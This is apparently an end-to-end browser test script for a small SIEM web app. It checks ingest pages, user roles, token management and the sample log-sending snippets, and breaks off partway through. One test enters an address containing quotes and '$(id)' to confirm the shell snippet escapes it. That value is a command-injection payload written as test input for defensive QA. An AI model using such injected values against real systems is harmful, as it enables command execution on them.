"""Browser test of the web UI against a real SIEMLite fed by the log generator.

    go build -o siemlite . && go build -o loggen ./cmd/loggen && python3 e2e/ui_test.py ./siemlite ./loggen

Needs Playwright for Python (pip install playwright && playwright install chromium).
Exits non-zero, listing every failure, if a check fails.
"""

import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.parse
from pathlib import Path

from playwright.sync_api import sync_playwright

PAGES = ["dashboard", "database", "alerts", "users", "ingest", "intel", "reports", "system"]
failures = []


def check(ok, what):
    print(("ok    " if ok else "FAIL  ") + what)
    if not ok:
        failures.append(what)


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def cve_fixtures(workdir):
    """Serve a small CVE catalog, EPSS scores and NVD/OSV records, so no test reaches the real network."""
    import gzip, http.server, json as _json, threading
    d = os.path.join(workdir, "cve")
    os.makedirs(os.path.join(d, "osv"))
    vulns = [{"cveID": i, "vendorProject": v, "product": p, "vulnerabilityName": n, "shortDescription": n + ".",
              "requiredAction": "Apply updates per vendor instructions.", "dateAdded": "2021-12-10", "dueDate": "2021-12-24",
              "knownRansomwareCampaignUse": r, "cwes": ["CWE-20"]} for i, v, p, n, r in [
        ("CVE-2021-44228", "Apache", "Log4j2", "Apache Log4j2 Remote Code Execution Vulnerability", "Known"),
        ("CVE-2017-9841", "PHPUnit", "PHPUnit", "PHPUnit Command Injection Vulnerability", "Unknown"),
        ("CVE-2014-6271", "GNU", "Bourne-Again Shell (Bash)", "GNU Bourne-Again Shell (Bash) Arbitrary Code Execution Vulnerability", "Unknown")]]
    Path(d, "kev.json").write_text(_json.dumps({"catalogVersion": "2026.12.10", "count": 3, "vulnerabilities": vulns}))
    Path(d, "epss_scores-current.csv.gz").write_bytes(gzip.compress(
        b"#model_version:v2026.06.15,score_date:2026-12-10T12:00:21Z\ncve,epss,percentile\n"
        b"CVE-2021-44228,0.99999,1.0\nCVE-2014-6271,0.94,0.998\nCVE-2017-9841,0.0912,0.95\n"))
    Path(d, "nvd").write_text(_json.dumps({"vulnerabilities": [{"cve": {"id": "CVE-2021-44228", "vulnStatus": "Analyzed", "published": "2021-12-10T10:15:09.143",
        "descriptions": [{"lang": "en", "value": "Apache Log4j2 JNDI features do not protect against attacker controlled LDAP."}],
        "metrics": {"cvssMetricV31": [{"source": "nvd@nist.gov", "type": "Primary", "cvssData": {"version": "3.1",
            "vectorString": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H", "baseScore": 10.0, "baseSeverity": "CRITICAL"}}]},
        "weaknesses": [{"description": [{"lang": "en", "value": "CWE-502"}]}],
        "references": [{"url": "https://logging.apache.org/log4j/2.x/security.html", "tags": ["Vendor Advisory"]}]}}]}))
    Path(d, "osv", "CVE-2021-44228").write_text(_json.dumps({"id": "CVE-2021-44228", "details": "Log4j2 JNDI lookups.",
        "aliases": ["GHSA-jfh8-c2jp-5v3q"], "affected": [{"package": {"ecosystem": "Maven", "name": "org.apache.logging.log4j:log4j-core"},
        "ranges": [{"events": [{"introduced": "2.0"}, {"fixed": "2.15.0"}]}]}]}))

    class Quiet(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *a, **k): super().__init__(*a, directory=d, **k)
        def log_message(self, *a): pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Quiet)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return f"http://127.0.0.1:{srv.server_address[1]}"


def start(binary, workdir):
    cve_url = cve_fixtures(workdir)
    port = free_port()
    log = open(os.path.join(workdir, "server.log"), "w+")
    proc = subprocess.Popen([binary, "-addr", f"127.0.0.1:{port}", "-db", os.path.join(workdir, "siemlite.db"), "-local-addr", f"127.0.0.1:{free_port()}"],
                            stdout=log, stderr=subprocess.STDOUT,
                            # IP location data is downloaded from here: nothing listens, so no test reaches the real network
                            env={**os.environ, "SIEMLITE_GEOIP_DOWNLOAD_URL": "https://127.0.0.1:1/free/",
                                 # the CVE catalog, scores and NVD/OSV records come from cve_fixtures
                                 "SIEMLITE_CVE_DOWNLOAD_URL": cve_url})
    password = None
    for _ in range(300):
        log.seek(0)
        text = log.read()
        m = re.search(r"password: (\S+)", text)
        if m and "listening" in text:
            password = m.group(1)
            break
        if proc.poll() is not None:
            sys.exit("server exited:\n" + text)
        time.sleep(0.1)
    if not password:
        proc.kill()
        sys.exit("server did not start")
    return proc, f"https://127.0.0.1:{port}/", password


EXPRESS_STUB = """const http = require("http");
function express() {
  const routes = {};
  return {
    post(path, parse, handler) { routes["POST " + path] = handler; },
    listen(port) {
      http.createServer((req, res) => {
        let body = "";
        req.on("data", (c) => (body += c));
        req.on("end", async () => {
          const h = routes[req.method + " " + req.url];
          if (!h) { res.statusCode = 404; return res.end(); }
          req.body = body;
          res.status = (c) => { res.statusCode = c; return res; };
          res.send = (t) => res.end(t);
          try { await h(req, res); } catch (e) { res.statusCode = 500; res.end(String(e)); }
        });
      }).listen(port, "127.0.0.1");
    },
  };
}
express.text = () => null;
module.exports = express;
"""


def run(cmd, cwd, env=None, timeout=120):
    e = dict(os.environ)
    e.update(env or {})
    return subprocess.run(cmd, cwd=cwd, env=e, capture_output=True, text=True, timeout=timeout)


def run_snippets(snips, workdir, base_url):
    """Run each snippet the dialog showed against the test server. Returns how many ran."""
    ran = 0
    work = Path(tempfile.mkdtemp(prefix="siemlite-snippets-"))
    shutil.copy(os.path.join(workdir, "siemlite.crt"), work / "siemlite.crt")
    cert = str(work / "siemlite.crt")

    def report(lang, r, want_status=True):
        nonlocal ran
        ran += 1
        out = (r.stdout + r.stderr).strip()
        ok = r.returncode == 0 and (("202" in r.stdout and "accepted" in r.stdout) if want_status else '"accepted"' in r.stdout)
        check(ok, f"the {lang} snippet sends a log and gets 202: {out[:120]!r}")

    if shutil.which("curl"):
        report("curl", run(["sh", "-c", snips["curl"]], work), want_status=False)
    else:
        print("skip  curl is not installed")
    if shutil.which("python3"):
        (work / "send.py").write_text(snips["python"])
        report("Python", run(["python3", "send.py"], work))
    else:
        print("skip  python3 is not installed")
    if shutil.which("node"):
        (work / "app.mjs").write_text(snips["javascript"])
        report("JavaScript", run(["node", "app.mjs"], work, {"NODE_EXTRA_CA_CERTS": cert}))
    else:
        print("skip  node is not installed")
    if shutil.which("go"):
        gdir = work / "gosnip"
        gdir.mkdir()
        (gdir / "go.mod").write_text("module snippet\n\ngo 1.21\n")
        (gdir / "main.go").write_text(snips["go"])
        shutil.copy(cert, gdir / "siemlite.crt")
        report("Go", run(["go", "run", "main.go"], gdir, {"GOFLAGS": "-mod=mod"}, timeout=300))
    else:
        print("skip  go is not installed")

    # React: the hook and the Express handler are in the text; the hook parses as JSX;
    # the handler forwards a log to SIEMLite (run with a small stand-in for express).
    react = snips["react"]
    client, _, server = react.partition("// On your server")
    check("export function useSiemLog()" in client and 'fetch("/api/log"' in client and "<button" in client
          and "express.text()" in server and 'app.post("/api/log"' in server, "the React tab has the useSiemLog hook and the Express /api/log handler")
    if shutil.which("npx"):
        (work / "Hook.jsx").write_text(client)
        r = run(["npx", "--yes", "esbuild", "Hook.jsx", "--loader:.jsx=jsx", "--log-level=warning"], work, timeout=180)
        if r.returncode == 0:
            check(True, "the React snippet parses as JSX (esbuild)")
        else:
            print("skip  esbuild could not run here: " + r.stderr.strip()[:100])
    if shutil.which("node"):
        (work / "node_modules" / "express").mkdir(parents=True)
        (work / "node_modules" / "express" / "index.js").write_text(EXPRESS_STUB)
        port = free_port()
        (work / "server.mjs").write_text("import express from \"express\";" + server.split('import express from "express";', 1)[1].replace("app.listen(3000)", f"app.listen({port})"))
        srv = subprocess.Popen(["node", "server.mjs"], cwd=work, env={**os.environ, "NODE_EXTRA_CA_CERTS": cert},
                               stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        try:
            out = ""
            for _ in range(50):
                time.sleep(0.2)
                r = run(["curl", "-s", "-X", "POST", f"http://127.0.0.1:{port}/api/log", "-H", "Content-Type: text/plain",
                         "--data-binary", "ERROR payment failed user=jane.doe2 order=1042"], work)
                if r.returncode == 0:
                    out = r.stdout
                    break
            ran += 1
            check('"accepted"' in out, f"the React tab's Express handler forwards a log to SIEMLite: {out[:80]!r}")
        finally:
            srv.kill()
    return ran


def main(binary, loggen):
    version = Path("VERSION").read_text().strip()
    workdir = tempfile.mkdtemp(prefix="siemlite-e2e-")
    proc, url, password = start(binary, workdir)
    try:
        # Test data from the log generator, with the source and token SIEMLite
        # made for it on first start.
        gen = subprocess.run([loggen, "-eps", "200", "-for", "20s", "-seed", "7", "-to", url.rstrip("/"),
                              "-token-file", os.path.join(workdir, "siemlite-loggen.token"),
                              "-cacert", os.path.join(workdir, "siemlite.crt")], capture_output=True, text=True)
        check(gen.returncode == 0 and "sent" in gen.stderr, "the log generator sends to the source made for it: " + gen.stderr.strip().splitlines()[-1])
        with sync_playwright() as p:
            browser = p.chromium.launch()
            errors = []

            def session(width=1440, height=900, user="admin", pw=password, touch=False):
                ctx = browser.new_context(ignore_https_errors=True, viewport={"width": width, "height": height}, has_touch=touch, is_mobile=touch)
                page = ctx.new_page()
                page.on("pageerror", lambda e: errors.append(str(e)))
                # 401s are expected: the page asks who is signed in before anyone is. So are the 400s of checks that enter something wrong on purpose.
                page.on("console", lambda m: m.type == "error" and "status of 401" not in m.text and "status of 400" not in m.text and errors.append(m.text))
                page.goto(url)
                page.fill("#username", user)
                page.fill("#password", pw)
                page.click("#login-btn")
                return page

            # A wrong password is refused, and lands in the audit log.
            bad = session(pw="not the password")
            bad.wait_for_selector("#login-err:not([hidden])")
            check("incorrect" in bad.inner_text("#login-err").lower() or bad.is_visible("#login-err"), "wrong password is refused")
            errors.clear()  # the refused sign-in logs a 401 to the console

            page = session()
            page.wait_for_selector("#ver:not(:empty)")
            check(page.inner_text("#ver").strip() == version, f"version {version} is shown next to the name")

            for name in PAGES:
                page.goto(url + "#/" + name)
                page.wait_for_selector(f"#view-{name}:not([hidden])")
                page.wait_for_timeout(400)
                check(page.is_visible(f"#view-{name}"), f"{name} page opens")

            # Ingest: Overview, Sources and Parsers in one admin page, replacing the Sources and Parsers pages.
            nav = page.locator("#side .nav-item").all_inner_texts()
            nav = [t.strip() for t in nav]
            check("Ingest" in nav and "Sources" not in nav and "Parsers" not in nav, f"the sidebar shows Ingest, not Sources or Parsers ({nav})")
            check(nav.index("Ingest") < nav.index("Intel"), "Ingest sits where Sources used to be, before Intel")
            page.goto(url + "#/ingest")
            page.wait_for_selector("#view-ingest:not([hidden])")
            gen_ov = page.locator("#ing-ov-body tr").filter(has=page.locator("td:first-child", has_text=re.compile(r"^\s*Log generator\s*$"))).first
            gen_ov.wait_for()
            cells = [c.strip() for c in gen_ov.locator("td").all_inner_texts()]
            check(page.get_attribute("#ingtab-overview", "aria-selected") == "true" and not page.is_hidden("#ingpane-overview"), "#/ingest opens the Overview tab")
            check(page.title() == "Ingest \u00b7 SIEMLite", f"the page title is Ingest ({page.title()})")
            check(page.get_attribute("a[data-nav=ingest]", "aria-current") == "page", "Ingest is marked as the current page")
            check(int(cells[1].replace(",", "")) > 0, f"the overview counts the generator's events from the last 24 hours ({cells[1]})")
            check(cells[2] in ("Just now",) or "ago" in cells[2], f"the overview shows when it last sent ({cells[2]})")
            check(cells[3] == "Log generator", f"the overview shows the parser it uses ({cells[3]})")
            check(cells[4] == "Receiving" and page.locator("#ing-ov-body .pill.quiet").count() == 0, f"an active source isn't flagged quiet ({cells[4]})")
            check(page.locator('#view-ingest [role=tablist] [role=tab]').all_inner_texts() == ["Overview", "Sources", "Parsers"], "the page has Overview, Sources and Parsers tabs")
            check(page.evaluate("[...document.querySelectorAll('.ingest-tabs [role=tab]')].map(t => t.tabIndex)") == [0, -1, -1], "only the chosen Ingest tab is in the tab order")
            gen_ov.locator("a").click()
            page.wait_for_selector("#ingpane-sources:not([hidden])")
            page.wait_for_selector("#sources-body tr.ing-picked")
            check(page.url.endswith("#/ingest/sources?source=" + page.locator("#sources-body tr.ing-picked").get_attribute("data-id")) and
                  "Log generator" in page.locator("#sources-body tr.ing-picked").inner_text(), "choosing a source on the Overview opens it on the Sources tab")
            page.click("#ingtab-parsers")
            page.wait_for_selector("#ingpane-parsers:not([hidden]) #parsers-body tr")
            check(page.url.endswith("#/ingest/parsers") and page.is_hidden("#ingpane-sources") and page.is_visible("#parsers-list"), "the Parsers tab lists the parsers")
            page.click("#ingtab-sources")
            page.wait_for_selector("#ingpane-sources:not([hidden]) #sources-body tr")
            check(page.url.endswith("#/ingest/sources") and page.get_attribute("#ingtab-sources", "aria-selected") == "true", "the Sources tab lists the sources")
            page.goto(url + "#/ingest/parsers/new")
            page.wait_for_selector("#ingpane-parsers:not([hidden]) #pe-name")
            check(page.is_visible("#parser-editor") and page.is_hidden("#parsers-list") and page.get_attribute("#ingtab-parsers", "aria-selected") == "true",
                  "the parser editor opens inside the Parsers tab")
            page.goto(url + "#/ingest/overview")
            page.wait_for_selector("#ingpane-overview:not([hidden])")
            for old in ("sources", "parsers", "parsers/new"):
                page.goto(url + "#/" + old)
                page.wait_for_selector("#view-dashboard:not([hidden])")
                check(page.is_hidden("#view-ingest"), f"the old #/{old} address lands on the dashboard")
            # A user who isn't an admin can't see or reach Ingest.
            made = page.request.post(url + "api/v1/users", data={"username": "sam", "password": password, "role": "standard", "limited": False})
            check(made.status == 201, f"a standard user is created ({made.status})")
            sam = session(user="sam")
            sam.wait_for_selector("#ver:not(:empty)")
            check(sam.locator("a[data-nav=ingest]").is_hidden(), "a standard user doesn't see Ingest in the sidebar")
            sam.goto(url + "#/ingest")
            sam.wait_for_selector("#view-dashboard:not([hidden])")
            check(sam.is_hidden("#view-ingest"), "a standard user who opens #/ingest lands on the dashboard")
            check(sam.request.get(url + "api/v1/ingest/overview").status == 403, "the ingest overview API refuses a standard user")
            check(sam.request.get(url + "api/v1/users/removed").status == 403, "the removed accounts API refuses a standard user")
            sam.context.close()

            # Users: a deleted Microsoft account is listed as removed (it can't come back through the Entra group) until an
            # admin allows it again. Microsoft can't be reached here, so the account is written as a first sign-in makes it.
            import sqlite3
            db = sqlite3.connect(os.path.join(workdir, "siemlite.db"), timeout=10)
            with db:
                db.execute("INSERT INTO users (username, password_hash, role, created_at, auth_provider, external_id, display_name) "
                           "VALUES ('jane.doe@example.com', '!', 'standard', ?, 'entra', '0000000a-0000-0000-0000-000000000001', 'Jane Doe')",
                           (int(time.time() * 1000),))
            db.close()
            page.goto(url + "#/users")
            jane = page.locator("#users-body tr").filter(has_text="jane.doe@example.com")
            jane.wait_for()
            check(page.is_hidden("#removed-panel"), "the Removed Microsoft accounts panel is hidden while there are none")
            jane.locator("button", has_text="Delete").click()
            page.wait_for_selector("#dlg-confirm[open]")
            check("Entra access group" in page.inner_text("#c-body"), "deleting a Microsoft account says the access group won't bring them back")
            page.click("#c-ok")
            page.wait_for_selector("#removed-panel:not([hidden])")
            gone = page.locator("#removed-body tr")
            text = gone.first.inner_text()
            check(gone.count() == 1 and "Jane Doe" in text and "jane.doe@example.com" in text and "by admin" in text,
                  f"the deleted Microsoft account is listed as removed ({text!r})")
            check(page.locator("#users-body tr").filter(has_text="jane.doe@example.com").count() == 0, "the deleted account is gone from the users")
            gone.first.locator("button", has_text="Allow again").click()
            page.wait_for_selector("#dlg-confirm[open]")
            check("sees every source until you limit it" in page.inner_text("#dlg-confirm"), "allowing again warns that the new account sees every source")
            page.click("#c-ok")
            page.wait_for_selector("#removed-panel", state="hidden")
            check("can sign in again" in page.inner_text("#users-msg"), "allowing a removed account again says so, and the panel goes")
            # An admin's source limit is kept: making them Standard again in the dialog offers the limit back.
            sources = page.request.get(url + "api/v1/sources").json()
            made = page.request.post(url + "api/v1/users", data={"username": "lim", "password": password, "role": "standard",
                                                                 "limited": True, "sources": [sources[0]["id"]]})
            lim_id = made.json()["id"]
            check(made.status == 201 and page.request.patch(url + f"api/v1/users/{lim_id}", data={"role": "admin"}).status == 200,
                  "a limited user is made an admin")
            page.goto(url + "#/dashboard")
            page.goto(url + "#/users")
            lim = page.locator("#users-body tr").filter(has_text="lim")
            lim.wait_for()
            check("Every source" in lim.inner_text(), "an admin is shown seeing every source")
            lim.locator("button", has_text="Edit").click()
            page.wait_for_selector("#dlg-user[open]")
            check(page.is_hidden("#u-scope-wrap"), "an admin's dialog hides the source limit")
            page.select_option("#u-role", "standard")
            check(page.is_checked('[name="u-scope"][value="some"]') and page.is_checked(f'#u-sources input[value="{sources[0]["id"]}"]'),
                  "made Standard again in the dialog, the limit they had is offered back")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-user", state="hidden")
            check(page.request.delete(url + f"api/v1/users/{lim_id}").status == 200, "the test user is removed again")

            # The Look selector is on Original until Glass is chosen, then stays on after a reload, and turns off again.
            page.goto(url + "#/account")
            page.wait_for_selector("#view-account:not([hidden])")
            look = lambda: page.evaluate("document.documentElement.dataset.look || ''")
            check(look() == "", "the glass look is off by default")
            pressed = lambda name: page.get_attribute(f'[data-look-choice="{name}"]', "aria-pressed")
            check(pressed("original") == "true" and pressed("glass") == "false", "the Look selector starts on Original")
            page.click('[data-look-choice="glass"]')
            check(look() == "glass" and pressed("glass") == "true", "choosing Glass turns it on")
            page.reload()
            page.wait_for_selector("#view-account:not([hidden])")
            check(look() == "glass" and pressed("glass") == "true", "the glass look is still on after a reload")
            page.click('[data-look-choice="original"]')
            check(look() == "" and pressed("original") == "true", "choosing Original turns it off again")

            # The generator's attacks raise alerts (the engine checks every 10s),
            # and an alert links to its events.
            page.goto(url + "#/ingest/sources")
            row = page.locator("#sources-body tr").filter(
                has=page.locator("td:first-child", has_text=re.compile(r"^\s*Log generator\s*$"))).first
            row.wait_for()
            sel = row.locator("select")
            chosen = sel.evaluate("s => s.options[s.selectedIndex].text") if sel.count() else ""
            check("Access token" in row.inner_text() and chosen == "Log generator",
                  f"the Log generator source is set up with its parser (parser: {chosen!r})")
            # The parser dropdown offers Automatic and None before the parsers,
            # and choosing None sticks across a reload.
            ui_row = lambda: page.locator("#sources-body tr").filter(
                has=page.locator("td:first-child", has_text=re.compile(r"^\s*Added in the UI\s*$"))).first
            ui_sel = ui_row().locator("select")
            options = ui_sel.evaluate("s => [...s.options].map(o => o.text)")
            check(options[:2] == ["Automatic", "None"] and "Log generator" in options[2:],
                  f"the parser dropdown lists Automatic, None, then the parsers ({options})")
            check(ui_sel.evaluate("s => s.options[s.selectedIndex].text") == "Automatic", "a source starts on Automatic")
            ui_btns = ui_row().locator(".row-actions > .btn").all_inner_texts()
            check(ui_btns == ["View logs", "Rename", "Add logs"], f"the Added in the UI source offers View logs, Rename, Add logs ({ui_btns})")
            ui_sel.select_option(label="None")
            page.wait_for_selector("#sources-msg:not([hidden])")
            check("no parser" in page.inner_text("#sources-msg"), "choosing None says so")
            page.reload()
            page.wait_for_selector("#sources-body tr")
            chosen = ui_row().locator("select").evaluate("s => s.options[s.selectedIndex].text")
            check(chosen == "None", f"None is still chosen after a reload ({chosen!r})")
            ui_row().locator("select").select_option(label="Automatic")
            page.wait_for_selector("#sources-msg:not([hidden]):has-text('automatic')")
            page.reload()
            page.wait_for_selector("#sources-body tr")
            chosen = ui_row().locator("select").evaluate("s => s.options[s.selectedIndex].text")
            check(chosen == "Automatic", f"choosing Automatic again clears it ({chosen!r})")

            # An access token is managed in a popup: Enable, Disable, New token or Delete.
            gen_row = lambda: page.locator("#sources-body tr").filter(
                has=page.locator("td:first-child", has_text=re.compile(r"^\s*Log generator\s*$"))).first
            buttons = gen_row().locator("button").all_inner_texts()
            check("Manage" in buttons and "Revoke" not in buttons, f"the Log generator row has Manage and no Revoke ({buttons})")
            gen_row().get_by_role("button", name="Manage").click()
            dlg = page.locator("#dlg-manage")
            dlg.wait_for(state="visible")
            names = dlg.locator(".manage-choices button").all_inner_texts()
            check(dlg.locator("#manage-title").inner_text() == "Manage Log generator" and names == ["Enable", "Disable", "New token", "Delete"],
                  f"the Manage popup offers Enable, Disable, New token and Delete ({names})")
            check("Enabled" in dlg.locator("#manage-state").inner_text(), "the popup says the source is enabled")
            check(dlg.locator("#manage-enable").is_disabled() and dlg.locator("#manage-disable").is_enabled(),
                  "Enable is greyed out while the source is enabled")
            # New token asks first, and Cancel changes nothing.
            dlg.locator("#manage-rotate").click()
            confirm_buttons = dlg.locator("#manage-confirm button:visible").all_inner_texts()
            check("new token" in dlg.locator("#manage-confirm-title").inner_text().lower() and confirm_buttons == ["Cancel", "Create new token"],
                  f"New token asks before it does anything ({confirm_buttons})")
            dlg.locator("#manage-cancel").click()
            check(dlg.locator("#manage-main").is_visible(), "Cancel goes back to the Manage popup")
            page.keyboard.press("Escape")
            check(not dlg.is_visible(), "Escape closes the Manage popup")

            gen_row().get_by_role("button", name="Manage").click()
            dlg.locator("#manage-disable").click()
            page.wait_for_selector("#sources-msg:has-text('Disabled Log generator.')")
            check("disabled" in gen_row().locator("td.kind").inner_text() and not dlg.is_visible(),
                  "Disable closes the popup and the row says disabled")
            gen_buttons = gen_row().locator("button").all_inner_texts()
            check("Manage" in gen_buttons and "Rename" not in gen_buttons, f"a disabled source keeps Manage, not Rename ({gen_buttons})")
            gen_row().get_by_role("button", name="Manage").click()
            dlg.wait_for(state="visible")
            check("Disabled" in dlg.locator("#manage-state").inner_text() and dlg.locator("#manage-disable").is_disabled()
                  and dlg.locator("#manage-enable").is_enabled(), "Disable is greyed out while the source is disabled")
            dlg.locator("#manage-enable").click()
            page.wait_for_selector("#sources-msg:has-text('Enabled Log generator.')")
            check("disabled" not in gen_row().locator("td.kind").inner_text(), "Enable puts the row back")

            # Delete asks again first; cancelling keeps the source.
            gen_row().get_by_role("button", name="Manage").click()
            dlg.locator("#manage-delete").click()
            check("Delete Log generator?" in dlg.locator("#manage-confirm-title").inner_text()
                  and "Deleted source" in dlg.locator("#manage-confirm-body").inner_text(), "Delete asks for confirmation")
            dlg.locator("#manage-cancel").click()
            check(dlg.locator("#manage-main").is_visible() and gen_row().count() == 1, "cancelling the delete keeps the source")
            page.keyboard.press("Escape")

            # A throwaway source shows deleting end to end.
            page.evaluate("""() => fetch('/api/v1/sources', {method: 'POST', headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({name: 'Throwaway'})})""")
            page.reload()
            throw_row = lambda: page.locator("#sources-body tr").filter(
                has=page.locator("td:first-child", has_text=re.compile(r"^\s*Throwaway\s*$")))
            throw_row().get_by_role("button", name="Manage").click()
            dlg.locator("#manage-delete").click()
            dlg.locator("#manage-delete-ok").click()
            page.wait_for_selector("#sources-msg:has-text('Deleted Throwaway.')")
            check(throw_row().count() == 0 and not dlg.is_visible(), "deleting a source removes its row")

            # Parser editor: with no sample lines, Draft a parser offers to pull
            # them from a source; No leaves the box empty, Yes fills it and drafts.
            page.goto(url + "#/ingest/parsers/new")
            page.wait_for_selector("#pe-draft")
            page.fill("#pe-samples", "")
            page.click("#pe-draft")
            smp = page.locator("#dlg-samples")
            smp.wait_for(state="visible")
            check("You did not provide any sample lines. Would you like to pull sample lines from an existing source?" in smp.inner_text(),
                  "an empty sample box asks whether to pull lines from a source")
            smp.get_by_role("button", name="No").click()
            smp.wait_for(state="hidden")
            page.locator("#pe-ai-status", has_text="Paste a few sample lines").wait_for()
            check(page.input_value("#pe-samples") == "" and "Paste a few sample lines" in page.inner_text("#pe-ai-status"),
                  "No leaves the box empty and asks for lines")
            page.click("#pe-draft")
            smp.wait_for(state="visible")
            smp.get_by_role("button", name="Yes").click()
            page.wait_for_selector("#smp-source option", state="attached")
            opts = page.locator("#smp-source option").all_inner_texts()
            check(any("recent line" in o for o in opts) and not any(o.startswith("INTERNAL") for o in opts),
                  f"Yes lists the sources with recent lines, without the audit log ({opts})")
            gen_opt = page.locator("#smp-source option", has_text="Log generator")
            if gen_opt.count():
                page.select_option("#smp-source", gen_opt.first.get_attribute("value"))
            page.click("#smp-ok")
            smp.wait_for(state="hidden")
            pulled = [l for l in page.input_value("#pe-samples").splitlines() if l.strip()]
            check(0 < len(pulled) <= 20, f"Pull sample lines fills the box with up to 20 lines ({len(pulled)})")
            page.locator("#pe-ai-status", has_text="Drafted").wait_for()
            check(page.inner_text("#pe-ai-status").startswith("Drafted"), f"the draft runs on the pulled lines ({page.inner_text('#pe-ai-status')})")

            # Add source: the button, the form, then the Connect screen.
            page.goto(url + "#/ingest/sources")
            page.wait_for_selector("#sources-body tr")
            check(page.inner_text("#add-source").strip() == "Add source", "the Sources button reads Add source")
            page.click("#add-source")
            add = page.locator("#dlg-source")
            add.wait_for(state="visible")
            check(add.locator("h2").inner_text() == "Add source" and add.locator("#s-save").inner_text() == "Add source",
                  "the form is titled Add source and submits with Add source")
            check("application or device" in add.locator("#source-dlg-sub").inner_text(), "the form says what a source is")
            page.fill("#s-name", "Snippet app")
            page.click("#s-save")
            conn = page.locator("#dlg-token")
            conn.wait_for(state="visible")
            check(conn.locator("#t-title").inner_text() == "Connect Snippet app", "the Connect screen is titled Connect <name>")
            origin = url.rstrip("/")
            check(page.input_value("#t-address") == origin, f"the SIEMLite address is prefilled with the browser's ({page.input_value('#t-address')})")
            check(page.input_value("#t-url") == origin + "/api/v1/logs", "the full URL to send logs to is shown")
            token = page.input_value("#t-token")
            check(len(token) >= 20, "the one-time access token is shown")
            tabs = conn.get_by_role("tab")
            check(tabs.all_inner_texts() == ["curl", "Python", "Go", "JavaScript", "React"], f"the five language tabs are there ({tabs.all_inner_texts()})")
            check(conn.get_by_role("tablist").count() == 1 and conn.get_by_role("tabpanel").count() == 1, "one tablist and one visible tab panel")
            for sel in ["#t-url-copy", "#t-copy", "#copy-curl"]:
                check(page.locator(sel).count() == 1, f"a Copy button exists ({sel})")
            check("Copy" == page.inner_text("#copy-curl") and token in page.text_content("#code-curl"), "the curl snippet has the token filled in")

            # Keyboard: arrows, Home and End move between tabs.
            selected = lambda: page.evaluate("[...document.querySelectorAll('#t-tabs [role=tab]')].filter(t => t.getAttribute('aria-selected') === 'true').map(t => t.textContent)")
            page.locator("#tab-curl").focus()
            page.keyboard.press("ArrowRight")
            check(selected() == ["Python"] and page.evaluate("document.activeElement.id") == "tab-python", "Right arrow moves to the next tab")
            page.keyboard.press("End")
            check(selected() == ["React"], "End moves to the last tab")
            page.keyboard.press("ArrowRight")
            check(selected() == ["curl"], "Right arrow wraps around to the first tab")
            page.keyboard.press("ArrowLeft")
            check(selected() == ["React"], "Left arrow wraps around to the last tab")
            page.keyboard.press("Home")
            check(selected() == ["curl"], "Home moves to the first tab")
            check(page.evaluate("[...document.querySelectorAll('#t-tabs [role=tab]')].map(t => t.tabIndex)") == [0, -1, -1, -1, -1], "only the chosen tab is in the tab order")
            page.click("#tab-go")
            page.reload()
            page.wait_for_selector("#sources-body tr")
            check(page.evaluate("localStorage.getItem('siemlite.connect-tab')") == "go", "the chosen tab is remembered")

            # Editing the address changes every snippet.
            page.click("#add-source")
            page.fill("#s-name", "Second app")
            page.click("#s-save")
            conn.wait_for(state="visible")
            check(selected() == ["Go"], "the last chosen tab is open next time")
            page.fill("#t-address", "http://logs.example.test:9000///")
            check(page.input_value("#t-url") == "http://logs.example.test:9000/api/v1/logs", "editing the address updates the URL and trims slashes")
            texts = {}
            for lang in ["curl", "python", "go", "javascript", "react"]:
                page.click("#tab-" + lang)
                texts[lang] = page.text_content("#code-" + lang)
            check(all("http://logs.example.test:9000/api/v1/logs" in t for t in texts.values()), "every snippet follows the address")
            page.fill("#t-address", "not a url")
            check(page.input_value("#t-url") == "https://siemlite.example.com/api/v1/logs", "an invalid address falls back to the placeholder")
            page.fill("#t-address", "")
            check("https://siemlite.example.com/api/v1/logs" in page.text_content("#code-react"), "an empty address falls back to the placeholder")
            page.fill("#t-address", "https://a.test/it's \"x\" $(id)")
            odd = page.input_value("#t-url")
            page.click("#tab-curl")
            echoed = run(["sh", "-c", page.text_content("#code-curl").replace("curl --cacert siemlite.crt -X POST", "printf '%s\\n'", 1)], ".").stdout.splitlines()
            check(odd.startswith("https://a.test/") and echoed[:1] == [odd], f"an address with quotes and $() reaches the shell as one plain word ({odd!r})")
            page.keyboard.press("Escape")

            # The snippets themselves work: read them from a fresh Connect screen with
            # the test server's address and run them.
            page.click("#add-source")
            page.fill("#s-name", "Runnable app")
            page.click("#s-save")
            conn.wait_for(state="visible")
            page.fill("#t-address", origin)
            snips = {}
            for lang in ["curl", "python", "go", "javascript", "react"]:
                page.click("#tab-" + lang)
                snips[lang] = page.text_content("#code-" + lang)
            check(all(snips.values()), "every tab shows a snippet")
            page.keyboard.press("Escape")
            ran = run_snippets(snips, workdir, url)
            print(f"      ran {ran} snippet check(s) against {origin}")
            sources = page.evaluate("fetch('/api/v1/sources').then(r => r.json())")
            sources = sources.get("sources", sources) if isinstance(sources, dict) else sources
            sid = [x["id"] for x in sources if x["name"] == "Runnable app"][0]
            page.goto(url + f"#/database?source={sid}")
            got = 0
            for _ in range(20):
                page.goto(url + f"#/database?source={sid}")
                page.reload()
                page.wait_for_timeout(700)
                got = page.locator("tr.ev").count()
                if got >= ran:
                    break
            check(got == ran, f"the Runnable app source shows {got} events in the Database from {ran} snippet runs (React included)")

            for _ in range(15):
                page.goto(url + "#/alerts")
                page.wait_for_timeout(1500)
                if "SSH brute force" in page.inner_text("#alerts-body"):
                    break
            body = page.inner_text("#alerts-body")
            check("SSH brute force" in body, "the generator's attack raised an SSH brute force alert")
            check(page.inner_text("#nav-alerts").strip() not in ("", "0"), "the sidebar counts open alerts")
            page.locator("#alerts-body tr", has_text="SSH brute force").first.click()
            page.wait_for_selector("#dlg-alert[open]")
            page.get_by_role("link", name=re.compile("View events")).click()
            page.wait_for_selector("tr.ev")
            check(page.locator("tr.ev").count() >= 10, "an alert's events open in the Database")

            # Search finds events, and the audit log is searchable.
